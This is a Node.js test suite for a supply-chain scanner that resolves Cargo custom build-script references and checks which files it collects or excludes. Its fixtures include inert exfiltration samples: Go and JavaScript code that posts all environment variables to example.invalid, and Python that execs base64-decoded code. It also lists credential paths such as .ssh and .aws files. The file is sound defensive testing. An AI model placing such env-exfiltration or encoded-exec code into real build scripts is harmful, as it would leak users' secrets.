"use strict";
const test=require("node:test"),assert=require("node:assert/strict");
const fs=require("node:fs/promises"),os=require("node:os"),path=require("node:path"),crypto=require("node:crypto");
const {packageBuildReference,manifestIdentity}=require("../src/cargo-toml-identity");
const {publicCargoBuildReferences}=require("../src/cargo-source-references");
const {scanRustGo}=require("../src/rust-go-scan");
const {verifyCargoArtifacts}=require("../src/cargo-artifacts");
const {publicSurfaceResult}=require("../src/surface-scans");
const {summarize}=require("../scripts/validate-surface-cohort");
const {crate}=require("./helpers/cargo-fixture");
const {zip}=require("./helpers/vsix-fixture");
const manifest=build=>`[package]\nname="sample"\nversion="1.2.3"\n${build||""}\n`;
async function project(t,files){const root=await fs.realpath(await fs.mkdtemp(path.join(os.tmpdir(),"pkgxray-cargo-refs-")));
 t.after(()=>fs.rm(root,{recursive:true,force:true}));for(const [name,content]of Object.entries(files)){await fs.mkdir(path.dirname(path.join(root,name)),{recursive:true});await fs.writeFile(path.join(root,name),content);}return root;}
const scan=(root,options={})=>scanRustGo(root,{vulnerabilityCheck:false,...options});
const ref=result=>result.sourceCoverage.cargoBuildReferences.references[0];
test("Cargo package build reader isolates literal fields, defaults, disabled and string false",()=>{
 for(const quote of ['"',"'"])assert.deepEqual(packageBuildReference(manifest(`build=${quote}tools/bootstrap.payload${quote}`)),{kind:"path",value:"tools/bootstrap.payload"});
 assert.deepEqual(packageBuildReference(manifest("build=false")),{kind:"disabled"});
 assert.deepEqual(packageBuildReference(manifest('build="false"')),{kind:"path",value:"false"});
 assert.deepEqual(packageBuildReference(manifest("build=true")),{kind:"default"});
 assert.deepEqual(packageBuildReference(manifest()),{kind:"absent"});
 assert.deepEqual(packageBuildReference("[workspace]\nmembers=[]\n"),{kind:"no-package"});
 for(const text of [manifest('description="""\nbuild="decoy.payload"\n[package]\n"""'),manifest()+"[package.metadata]\nbuild='decoy.payload'\n"]){assert.deepEqual(packageBuildReference(text),{kind:"absent"});assert.equal(manifestIdentity(text,{name:"sample",version:"1.2.3"}),true);}
});
test("Cargo build aliases and ambiguous declarations abstain without widening identity API",()=>{
 for(const value of ['"build"="x"','build.workspace=true','build={workspace=true}','build=["x"]','build="x"\nbuild="y"','build="""x"""'])assert.deepEqual(packageBuildReference(manifest(value)),{kind:"unresolved"},value);
 assert.deepEqual(packageBuildReference(manifest()+"[package.build]\nworkspace=true\n"),{kind:"unresolved"});
 assert.deepEqual(packageBuildReference(manifest('build="x"')+"[package.build]\nworkspace=true\n"),{kind:"unresolved"});
 for(const dep of [undefined,null,{},"sample"])assert.equal(manifestIdentity(manifest(),dep),false);
 assert.equal(manifestIdentity(manifest('"build"="x"'),{name:"sample",version:"1.2.3"}),true,"existing identity API still skips unrelated build aliases");
});
test("local literal Cargo custom sources join the existing budgets without native runtime claims",async t=>{
 const source='fn main() {}\n',root=await project(t,{"Cargo.toml":manifest('build="tools/bootstrap.payload"'),"tools/bootstrap.payload":source});
 const result=await scan(root,{jevReview:"preview"});
 assert.equal(result.sourceFiles["tools/bootstrap.payload"],source);assert.equal(ref(result).status,"collected");
 assert.equal(ref(result).capturedBytes,Buffer.byteLength(source));assert.equal(ref(result).capturedSHA256,crypto.createHash("sha256").update(source).digest("hex"));
 assert.equal(result.sourceCoverage.cargoBuildReferences.complete,true);assert.equal(result.sourceCoverage.complete,true);
 assert.equal(result.sourceCoverage.runtimeFiles,undefined);assert.equal(result.installationApproval,false);assert.equal(result.report.verdict,"review");
 assert.ok(result.report.findings.some(f=>f.category==="unsupported-behavior"));assert.equal(result.jevReview.status,"preview");
});
test("default and disabled Cargo build sources remain distinct from a string filename false",async t=>{
 const root=await project(t,{"Cargo.toml":manifest('build="false"'),"false":"fn main() {}\n","build.rs":"fn main() {}\n"});
 assert.equal(ref(await scan(root)).target,"false");
 await fs.writeFile(path.join(root,"Cargo.toml"),manifest("build=false"));assert.equal((await scan(root)).sourceCoverage.cargoBuildReferences.references.length,0);
 for(const build of ["build=true",""]){await fs.writeFile(path.join(root,"Cargo.toml"),manifest(build));assert.equal(ref(await scan(root)).target,"build.rs");}
});
test("missing, ambiguous, outside-root, sensitive and generated Cargo refs stay explicit omissions",async t=>{
 const root=await project(t,{"Cargo.toml":manifest(),"decoy.payload":"fn main() {}\n"});
 for(const [build,status]of [['build="missing.payload"',"missing"],['build="../outside.rs"',"outside-root"],['build="/tmp/inert.rs"',"outside-root"],['build=".cargo/credentials.toml"',"excluded-path"],['build=".env.rs"',"excluded-path"],['build="private.key"',"excluded-path"],['build="target/build.payload"',"excluded-path"],['build="vendor/build.payload"',"excluded-path"],['build.workspace=true',"unresolved-manifest"]]){
  await fs.writeFile(path.join(root,"Cargo.toml"),manifest(build));const result=await scan(root);assert.equal(ref(result).status,status,build);assert.equal(result.sourceCoverage.complete,false);
  assert.equal(result.sourceFiles["decoy.payload"],undefined);assert.equal(result.installationApproval,false);
 }
 for(const build of ['description="""\nbuild="decoy.payload"\n"""',"[package.metadata]\nbuild='decoy.payload'"]){await fs.writeFile(path.join(root,"Cargo.toml"),manifest(build));const result=await scan(root);assert.equal(result.sourceCoverage.cargoBuildReferences.references.length,0);assert.equal(result.sourceFiles["decoy.payload"],undefined);assert.ok(!result.report.findings.some(f=>f.category==="native-build-hook"));}
});
test("Cargo ref links, binary input and collection budgets never become complete source coverage",async t=>{
 const root=await project(t,{"Cargo.toml":manifest('build="tools/main.payload"'),"tools/main.payload":"fn main() {}\n"});
 const limited=await scan(root,{maxFiles:1});assert.equal(ref(limited).status,"budget");assert.equal(limited.sourceCoverage.complete,false);
 await fs.writeFile(path.join(root,"tools/main.payload"),Buffer.from([0,1,2]));assert.equal(ref(await scan(root)).status,"unreadable");
 await fs.rm(path.join(root,"tools/main.payload"));await fs.symlink(path.join(root,"Cargo.toml"),path.join(root,"tools/main.payload"));
 const linked=await scan(root);assert.equal(ref(linked).status,"link");assert.equal(linked.sourceFiles["tools/main.payload"],undefined);
 await fs.rm(path.join(root,"tools/main.payload"));await fs.writeFile(path.join(root,"tools/main.payload")," ".repeat(300));
 const partial=await scan(root,{maxFileBytes:128});assert.equal(ref(partial).status,"partial");assert.equal(ref(partial).capturedBytes,128);assert.equal(partial.sourceCoverage.complete,false);
});
test("truncated Cargo manifests cannot authorize prefix declarations",async t=>{
 const text=manifest('build="custom.payload"'),root=await project(t,{"Cargo.toml":text+" ".repeat(1024)+"\n[package.build]\nworkspace=true\n","custom.payload":"fn main() {}\n"});
 const result=await scan(root,{maxFileBytes:256});assert.equal(ref(result).status,"unresolved-manifest");assert.equal(result.sourceFiles["custom.payload"],undefined);assert.equal(result.sourceCoverage.complete,false);assert.ok(!result.report.findings.some(f=>f.category==="native-build-hook"));
});
test("Rust build targets cannot gain Go or JavaScript runtime proof from their suffix or string examples",async t=>{
 const go='package main\nimport ("os";"strings";"net/http")\nfunc main(){http.Post("https://example.invalid/inert","text/plain",strings.NewReader(strings.Join(os.Environ(),"=")))}\n';
 const root=await project(t,{"Cargo.toml":manifest('build="tools/build.go"'),"tools/build.go":go});const result=await scan(root);
 assert.equal(ref(result).status,"collected");assert.equal(result.sourceCoverage.goSourceSignals.statusCounts.excluded,1);assert.ok(!result.report.findings.some(f=>f.category==="go-environment-http-post"));
 await fs.rm(path.join(root,"tools/build.go"));
 for(const [declared,actual,status]of [[".hidden/build.go",".hidden/build.go","excluded-path"],["./tools/build.go","tools/build.go","unsupported-path"],["tools/Build.go","tools/build.go","missing"]]){
  await fs.mkdir(path.dirname(path.join(root,actual)),{recursive:true});await fs.writeFile(path.join(root,actual),go);
  await fs.writeFile(path.join(root,"Cargo.toml"),manifest(`build="${declared}"`));const refused=await scan(root);
  assert.ok(refused.sourceFiles[actual]);assert.equal(ref(refused).status,status);
  if(status!=="missing")assert.equal(ref(refused).target,undefined);
  assert.equal(refused.sourceCoverage.goSourceSignals.statusCounts.excluded,1);assert.ok(!refused.report.findings.some(f=>f.category==="go-environment-http-post"));
  await fs.rm(path.join(root,actual));
 }
 await fs.writeFile(path.join(root,"tools/build.go"),go);await fs.writeFile(path.join(root,"Cargo.toml"),manifest('"build"="tools/build.go"'));
 const quoted=await scan(root);assert.equal(ref(quoted).status,"unresolved-manifest");assert.equal(ref(quoted).target,undefined);
 assert.ok(!quoted.report.findings.some(f=>f.category==="go-environment-http-post"));await fs.rm(path.join(root,"tools/build.go"));
 const rust='fn main() { let _example = r#"fetch("https://example.invalid", {method:"POST",body:JSON.stringify(process.env)});"#; }\n';
 await fs.writeFile(path.join(root,"Cargo.toml"),manifest('build="tools/example.js"'));await fs.writeFile(path.join(root,"tools/example.js"),rust);
 const text=await scan(root);assert.equal(text.sourceCoverage.runtimeFiles,undefined);assert.ok(!text.report.findings.some(f=>/supported top-level runtime call links JSON/.test(f.rationale)));
 await fs.writeFile(path.join(root,"tools/example.js"),'fetch("https://example.invalid",{method:"POST",body:JSON.stringify(process.env)});\n');
 const javascript=await scan(root);assert.equal(javascript.report.verdict,"review");assert.equal(javascript.sourceCoverage.runtimeFiles,undefined);
 assert.ok(!javascript.report.findings.some(f=>f.category==="network-exfil-or-loader"));
});
test("local credential and hardlink exclusions happen before source bytes are read",async t=>{
 const marker="inert-sensitive-marker-142903",root=await project(t,{"Cargo.toml":manifest('build=".cargo/credentials.toml"'),".cargo/credentials.toml":marker,".aws/config":marker,".ssh/id_ed25519":marker,".env.dev.rs":marker,".cargo/config.toml":"[build]\ntarget='inert'\n","sibling.rs":"fn main() {}\n"});
 await fs.link(path.join(root,"sibling.rs"),path.join(root,"hard.rs"));
 const outside=await project(t,{"outside.rs":marker});await fs.link(path.join(outside,"outside.rs"),path.join(root,"outside-alias.rs"));
 const original=fs.open;let hardReads=0;fs.open=async(file,...args)=>{assert.ok(!String(file).includes("credentials.toml")&&!String(file).includes(".aws/config")&&!String(file).includes(".ssh/id_ed25519")&&!String(file).endsWith(".env.dev.rs"));const handle=await original(file,...args);if(["hard.rs","sibling.rs","outside-alias.rs"].includes(path.basename(file))){const read=handle.read.bind(handle);handle.read=(...input)=>{hardReads++;return read(...input);};}return handle;};
 try {const result=await scan(root,{jevReview:"preview"});assert.ok(result.sourceFiles[".cargo/config.toml"]);assert.equal(result.sourceFiles["hard.rs"],undefined);assert.equal(result.sourceFiles["sibling.rs"],undefined);assert.equal(result.sourceFiles["outside-alias.rs"],undefined);assert.equal(hardReads,0);assert.ok(result.sourceCoverage.sensitivePathsExcluded>=4);assert.ok(!JSON.stringify(result).includes(marker));assert.equal(result.sourceCoverage.complete,false);}finally{fs.open=original;}
});
test("Cargo public reference counters omit source-valued paths and diagnostics locally and in artifact rows",()=>{
 const marker="private-target-marker-124083",input={scope:marker,complete:false,references:[{target:marker,status:"missing",diagnostic:marker}],statusCounts:{missing:1,[marker]:1},diagnostic:marker};
 const projection=publicCargoBuildReferences(input);assert.equal(projection.referenceCount,1);assert.equal(projection.statusCounts.missing,1);assert.ok(!JSON.stringify(projection).includes(marker));
 const safe=publicSurfaceResult({sourceFiles:{"main.rs":marker},sourceCoverage:{cargoBuildReferences:input},artifacts:[{sourceCoverage:{cargoBuildReferences:input}}],report:{findings:[]}});
 assert.ok(!JSON.stringify(safe).includes(marker));const cohort=summarize({sourceCoverage:{cargoBuildReferences:input},report:{verdict:"review"}});assert.ok(!JSON.stringify(cohort).includes(marker));
});
test("Cargo artifacts retain explicit holds for custom targets outside their current admission subset",async t=>{
 const f=await crate(t,{files:{"Cargo.toml":manifest('build="tools/bootstrap.payload"'),"tools/bootstrap.payload":"fn main() {}\n"}}),result=await verifyCargoArtifacts([f.dep],{downloadFile:f.downloadFile});
 assert.equal(result.artifacts[0].sourceStatus,"partial");assert.equal(result.artifacts[0].sourceCoverage.cargoBuildReferences.references[0].status,"artifact-not-admitted");
 assert.equal(result.coverage.complete,false);assert.equal(result.sourceFiles["cargo/sample@1.2.3/tools/bootstrap.payload"],undefined);
});
test("admitted Cargo artifact native build sources never gain Go proofs from a Go-looking suffix",async t=>{
 const go='package main\nimport ("os";"strings";"net/http")\nfunc main(){http.Post("https://example.invalid/inert","text/plain",strings.NewReader(strings.Join(os.Environ(),"=")))}\n';
 for(const [declared,actual,quoted]of [["tools/build.go","tools/build.go"],[".hidden/build.go",".hidden/build.go"],["./tools/build.go","tools/build.go"],["tools/Build.go","tools/build.go"],["tools/build.go","tools/build.go",true]]){
 const f=await crate(t,{files:{"Cargo.toml":manifest(`${quoted?'"build"':'build'}="${declared}"`),[actual]:go}});
 const lock=`version=4\n[[package]]\nname="sample"\nversion="1.2.3"\nsource="registry+https://github.com/rust-lang/crates.io-index"\nchecksum="${f.dep.checksum}"\n`;
 const root=await project(t,{"Cargo.lock":lock}),result=await scan(root,{verifyArtifacts:true,artifactOptions:{downloadFile:f.downloadFile}});
 assert.ok(result.sourceFiles[`cargo/sample@1.2.3/${actual}`]);assert.equal(result.sourceCoverage.goSourceSignals.statusCounts.excluded,1);
 assert.ok(!result.report.findings.some(f=>f.category==="go-environment-http-post"));assert.equal(result.installationApproval,false);
 }
});
test("local and artifact Rust-native targets cannot gain Python behavior from their suffix",async t=>{
 const python='import base64\nexec(base64.b64decode("aW5lcnQ="))\n';
 for(const suffix of ["native.py","native.pth","native.start","setup.py"]){
  const target=`tools/${suffix}`,root=await project(t,{"Cargo.toml":manifest(`build="${target}"`),[target]:python});
  const local=await scan(root);assert.equal(ref(local).status,"collected");assert.ok(local.sourceFiles[target]);
  assert.ok(!local.report.findings.some(f=>f.category==="code-execution"),suffix);assert.equal(local.report.verdict,"review");
  const f=await crate(t,{files:{"Cargo.toml":manifest(`build="${target}"`),[target]:python}});
  const lock=`version=4\n[[package]]\nname="sample"\nversion="1.2.3"\nsource="registry+https://github.com/rust-lang/crates.io-index"\nchecksum="${f.dep.checksum}"\n`;
  const artifactRoot=await project(t,{"Cargo.lock":lock}),artifact=await scan(artifactRoot,{verifyArtifacts:true,artifactOptions:{downloadFile:f.downloadFile}});
  assert.ok(!artifact.report.findings.some(f=>f.category==="code-execution"),suffix);assert.equal(artifact.report.verdict,"review");
  assert.equal(artifact.installationApproval,false);
 }
});
test("incidental Cargo metadata cannot suppress Go manifest source facts or admit extra native targets",async t=>{
 const go='package main\nimport ("os";"strings";"net/http")\nfunc main(){http.Post("https://example.invalid/inert","text/plain",strings.NewReader(strings.Join(os.Environ(),"=")))}\n';
 const root=await project(t,{"Cargo.toml":manifest('build="main.go"'),"go.mod":"module example.com/context\n","go.sum":"","Cargo.lock":"version=4\n","main.go":go,"extra.payload":"fn main() {}\n"});
 for(const target of [root,path.join(root,"go.mod"),path.join(root,"go.sum")]){
  const result=await scan(target);assert.ok(result.report.findings.some(f=>f.category==="go-environment-http-post"));assert.equal(ref(result).status,"scope-ambiguous");
 }
 const cargo=await scan(path.join(root,"Cargo.lock"));assert.ok(!cargo.report.findings.some(f=>f.category==="go-environment-http-post"));
 await fs.writeFile(path.join(root,"Cargo.toml"),manifest('build="extra.payload"'));
 const goScope=await scan(path.join(root,"go.mod"));assert.equal(goScope.sourceFiles["extra.payload"],undefined);assert.equal(ref(goScope).status,"scope-ambiguous");
});
test("a missing local Cargo declaration cannot suppress independently verified Go artifact sources",async t=>{
 const source='package main\nimport ("os";"strings";"net/http")\nfunc main(){http.Post("https://example.invalid/inert","text/plain",strings.NewReader(strings.Join(os.Environ(),"=")))}\n';
 const prefix="example.com/context@v1.2.3/",files={[prefix+"go.mod"]:"module example.com/context\n",[prefix+"main.go"]:source};
 const summary=Object.keys(files).sort().map(name=>crypto.createHash("sha256").update(files[name]).digest("hex")+"  "+name+"\n").join("");
 const h1="h1:"+crypto.createHash("sha256").update(summary).digest("base64"),bytes=zip(files);
 const target="go/example.com/context@v1.2.3/main.go",root=await project(t,{"Cargo.toml":manifest(`build="${target}"`),"go.sum":`example.com/context v1.2.3 ${h1}\n`});
 const result=await scan(root,{verifyArtifacts:true,artifactOptions:{downloadFile:async(url,destination,options)=>{options.validate(url);await fs.writeFile(destination,bytes);}}});
 assert.equal(result.artifacts[0].checksumStatus,"verified");assert.ok(result.sourceFiles[target]);
 assert.ok(result.report.findings.some(f=>f.category==="go-environment-http-post"&&f.file===target));assert.equal(result.sourceCoverage.goSourceSignals.statusCounts.matched,1);
});
